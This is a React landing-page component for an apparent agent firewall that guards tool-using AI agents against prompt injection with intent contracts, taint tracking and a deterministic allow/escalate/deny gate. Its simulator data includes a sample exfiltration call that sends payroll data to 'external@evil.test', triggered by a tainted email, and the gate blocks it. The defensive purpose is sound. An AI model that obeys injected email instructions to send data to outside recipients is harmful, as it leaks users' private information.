import { useEffect, useState } from 'react';
import {
  ArrowRight,
  Lock,
  ShieldCheck,
  Fingerprint,
  Terminal,
  FileText,
  BarChart3,
  Activity,
  Sparkles,
} from 'lucide-react';
import PassportChip from '../components/PassportChip';
import StatusBadge from '../components/StatusBadge';
import type { Decision, IntentContract } from '../lib/api';

export type AppTab = 'landing' | 'contract' | 'sandbox' | 'benchmarks' | 'stories';

interface LandingViewProps {
  firewallEnabled: boolean;
  contract?: IntentContract;
  onNavigate: (tab: AppTab) => void;
}

interface PipelineScenario {
  id: string;
  label: string;
  tool: string;
  args: string;
  tainted: boolean;
  originEmailId?: string;
  rule: string;
  latencyMs: string;
  decision: Decision;
  explanation: string;
}

const SCENARIOS: PipelineScenario[] = [
  {
    id: 'trusted-read',
    label: 'Trusted Read',
    tool: 'read_email',
    args: '{ folder: "inbox", limit: 5 }',
    tainted: false,
    rule: 'R1 • Read-Only Capability',
    latencyMs: '0.4 ms',
    decision: 'ALLOW',
    explanation: 'Read-only tool invoked under trusted user intent with zero taint.',
  },
  {
    id: 'exfil-deny',
    label: 'Exfiltration Block',
    tool: 'send_email',
    args: '{ to: "external@evil.test", body: "<payroll>" }',
    tainted: true,
    originEmailId: 'email_42',
    rule: 'R3 • Recipient Allow-List Violation',
    latencyMs: '0.7 ms',
    decision: 'DENY',
    explanation: 'Recipient is outside the compiled Intent Contract allow-list.',
  },
  {
    id: 'hitl-escalate',
    label: 'Tainted Escalation',
    tool: 'send_email',
    args: '{ to: "manager@company.com", body: "<summary>" }',
    tainted: true,
    originEmailId: 'email_17',
    rule: 'R4 • Tainted Outbound Gate',
    latencyMs: '0.6 ms',
    decision: 'ESCALATE',
    explanation: 'Allow-listed recipient, but payload carries tainted email provenance — paused for HITL.',
  },
];

const PILLARS = [
  {
    icon: Lock,
    title: 'Pre-Read Intent Contracts',
    description:
      'Compile allowed tools, recipient allow-lists, and outbound limits from the trusted user prompt before any untrusted email enters context.',
  },
  {
    icon: Fingerprint,
    title: 'Taint Passports & Provenance',
    description:
      'Track every argument back to its origin. Untrusted email payloads carry TAINTED passports that cannot silently widen capabilities.',
  },
  {
    icon: ShieldCheck,
    title: 'Deterministic Gate & HITL',
    description:
      'Every tool call is evaluated deterministically into ALLOW, ESCALATE (with raw un-truncated human review), or DENY with idempotency protection.',
  },
] as const;

export default function LandingView({ firewallEnabled, contract, onNavigate }: LandingViewProps) {
  const [activeIdx, setActiveIdx] = useState(1);
  const [paused, setPaused] = useState(false);

  useEffect(() => {
    if (paused) return;
    const timer = window.setInterval(() => {
      setActiveIdx((prev) => (prev + 1) % SCENARIOS.length);
    }, 3600);
    return () => window.clearInterval(timer);
  }, [paused]);

  const current = SCENARIOS[activeIdx];
  const effectiveDecision: Decision = firewallEnabled ? current.decision : 'ALLOW';

  return (
    <div className="space-y-8 animate-fade-slide">
      <section className="rounded-2xl bg-arctic-shell bg-arctic-grid text-white p-8 sm:p-10 border border-slate-800 shadow-xl relative overflow-hidden">
        <div className="pointer-events-none absolute -top-24 -right-24 w-96 h-96 rounded-full bg-arctic-highlight/20 blur-3xl" />

        <div className="relative grid grid-cols-1 lg:grid-cols-12 gap-8 items-center">
          <div className="lg:col-span-7 space-y-5">
            <div className="inline-flex items-center gap-2.5 px-3.5 py-1 rounded-full bg-slate-900/90 border border-slate-700 text-xs font-medium text-cyan-300 shadow-sm">
              <Sparkles className="w-3.5 h-3.5 text-arctic-highlight" />
              <span>Deterministic Agent Firewall</span>
              <span className="text-slate-600">|</span>
              <span className={`inline-flex items-center gap-1.5 ${firewallEnabled ? 'text-emerald-300' : 'text-red-300'}`}>
                <span
                  className={`w-1.5 h-1.5 rounded-full ${
                    firewallEnabled ? 'bg-emerald-400 animate-pulse' : 'bg-red-400'
                  }`}
                />
                {firewallEnabled ? 'Gate Enforced' : 'Gate Bypassed'}
              </span>
            </div>

            <h1 className="text-3xl sm:text-5xl font-bold tracking-tight leading-[1.12]">
              Capability-based execution control for{' '}
              <span className="text-transparent bg-clip-text bg-gradient-to-r from-cyan-300 to-sky-400">
                tool-using AI agents.
              </span>
            </h1>

            <p className="text-slate-300 text-base max-w-2xl leading-relaxed">
              LeashGuard isolates untrusted prompt injections from privileged tool execution using
              immutable Intent Contracts, Data Passports, and a deterministic R0–R5 policy gate.
            </p>

            <div className="flex flex-wrap items-center gap-3 pt-1">
              <button
                type="button"
                onClick={() => onNavigate('sandbox')}
                className="inline-flex items-center gap-2 px-5 py-2.5 rounded-lg text-sm font-semibold bg-arctic-accent hover:bg-arctic-highlight text-white shadow-md shadow-cyan-950/50 transition-all hover:-translate-y-0.5"
              >
                <Terminal className="w-4 h-4" />
                Launch Judge Sandbox
                <ArrowRight className="w-4 h-4" />
              </button>
              <button
                type="button"
                onClick={() => onNavigate('contract')}
                className="inline-flex items-center gap-2 px-5 py-2.5 rounded-lg text-sm font-semibold bg-slate-800/90 hover:bg-slate-700 text-slate-100 border border-slate-700 transition-all hover:-translate-y-0.5"
              >
                <FileText className="w-4 h-4" />
                Configure Contract
              </button>
            </div>
          </div>

          <div
            className="lg:col-span-5"
            onMouseEnter={() => setPaused(true)}
            onMouseLeave={() => setPaused(false)}
          >
            <div className="rounded-xl bg-slate-950/90 border border-slate-700/80 p-5 space-y-4 shadow-2xl backdrop-blur">
              <div className="flex items-center justify-between text-xs text-slate-400 font-mono">
                <span className="inline-flex items-center gap-1.5 text-cyan-300">
                  <Activity className="w-3.5 h-3.5" />
                  LIVE POLICY SIMULATOR
                </span>
                <span>{current.latencyMs}</span>
              </div>

              <div className="grid grid-cols-3 gap-1.5 bg-slate-900 p-1 rounded-lg border border-slate-800">
                {SCENARIOS.map((sc, idx) => (
                  <button
                    key={sc.id}
                    type="button"
                    onClick={() => {
                      setPaused(true);
                      setActiveIdx(idx);
                    }}
                    className={`px-2 py-1.5 rounded-md text-[11px] font-medium transition-colors ${
                      idx === activeIdx
                        ? 'bg-arctic-accent text-white shadow-sm'
                        : 'text-slate-400 hover:text-slate-200'
                    }`}
                  >
                    {sc.label}
                  </button>
                ))}
              </div>

              <div
                key={current.id}
                className="p-4 rounded-lg bg-slate-900/90 border border-slate-800 space-y-3 animate-fade-slide"
              >
                <div className="flex items-center justify-between gap-2">
                  <code className="text-xs font-mono text-cyan-200">{current.tool}</code>
                  <StatusBadge decision={effectiveDecision} />
                </div>

                <pre className="text-[11px] font-mono text-slate-300 bg-slate-950 p-2.5 rounded border border-slate-800 overflow-x-auto">
                  {current.args}
                </pre>

                <div className="flex flex-wrap items-center justify-between gap-2">
                  <PassportChip tainted={current.tainted} originEmailId={current.originEmailId} />
                  <span className="text-[11px] font-mono text-slate-400">{current.rule}</span>
                </div>

                <p className="text-xs text-slate-300 leading-relaxed border-t border-slate-800 pt-2.5">
                  {firewallEnabled
                    ? current.explanation
                    : 'Firewall bypassed — tool call executes without capability enforcement.'}
                </p>
              </div>
            </div>
          </div>
        </div>
      </section>

      {contract && (
        <section className="grid grid-cols-2 sm:grid-cols-4 gap-4">
          <div className="bg-white border border-slate-200 rounded-xl p-4 shadow-sm">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-500">
              Active Session
            </p>
            <p className="mt-1 text-sm font-mono font-semibold text-arctic-shell truncate">
              {contract.session_id}
            </p>
          </div>
          <div className="bg-white border border-slate-200 rounded-xl p-4 shadow-sm">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-500">
              Allowed Tools
            </p>
            <p className="mt-1 text-lg font-semibold text-arctic-accent">
              {contract.allowed_tools.length} bound
            </p>
          </div>
          <div className="bg-white border border-slate-200 rounded-xl p-4 shadow-sm">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-500">
              Allow-Listed Recipients
            </p>
            <p className="mt-1 text-lg font-semibold text-arctic-shell">
              {contract.allowed_recipients.length}
            </p>
          </div>
          <div className="bg-white border border-slate-200 rounded-xl p-4 shadow-sm">
            <p className="text-[11px] font-semibold uppercase tracking-wider text-slate-500">
              Max Outbound Sends
            </p>
            <p className="mt-1 text-lg font-semibold text-arctic-shell">
              {contract.max_outbound_sends}
            </p>
          </div>
        </section>
      )}

      <section className="grid grid-cols-1 md:grid-cols-3 gap-5">
        {PILLARS.map(({ icon: Icon, title, description }) => (
          <div
            key={title}
            className="bg-white border border-slate-200 rounded-xl p-6 space-y-3 shadow-sm hover:shadow-md hover:border-arctic-accent/50 transition-all"
          >
            <div className="w-10 h-10 rounded-lg bg-arctic-tint border border-arctic-accent/20 flex items-center justify-center text-arctic-accent">
              <Icon className="w-5 h-5" />
            </div>
            <h2 className="text-base font-semibold text-arctic-shell">{title}</h2>
            <p className="text-sm text-slate-600 leading-relaxed">{description}</p>
          </div>
        ))}
      </section>

      <section className="bg-arctic-tint border border-arctic-accent/30 rounded-xl p-6 flex flex-wrap items-center justify-between gap-4 shadow-sm">
        <div>
          <h2 className="text-base font-semibold text-arctic-shell">Ready to evaluate?</h2>
          <p className="text-sm text-slate-600">
            Inspect Attack Success Rate (ASR) across benign and adversarial suites in the Evaluation Harness.
          </p>
        </div>
        <button
          type="button"
          onClick={() => onNavigate('benchmarks')}
          className="inline-flex items-center gap-2 px-4 py-2 rounded-lg text-sm font-semibold bg-arctic-shell hover:bg-slate-800 text-white transition-colors"
        >
          <BarChart3 className="w-4 h-4" />
          Open Benchmarks
        </button>
      </section>
    </div>
  );
}
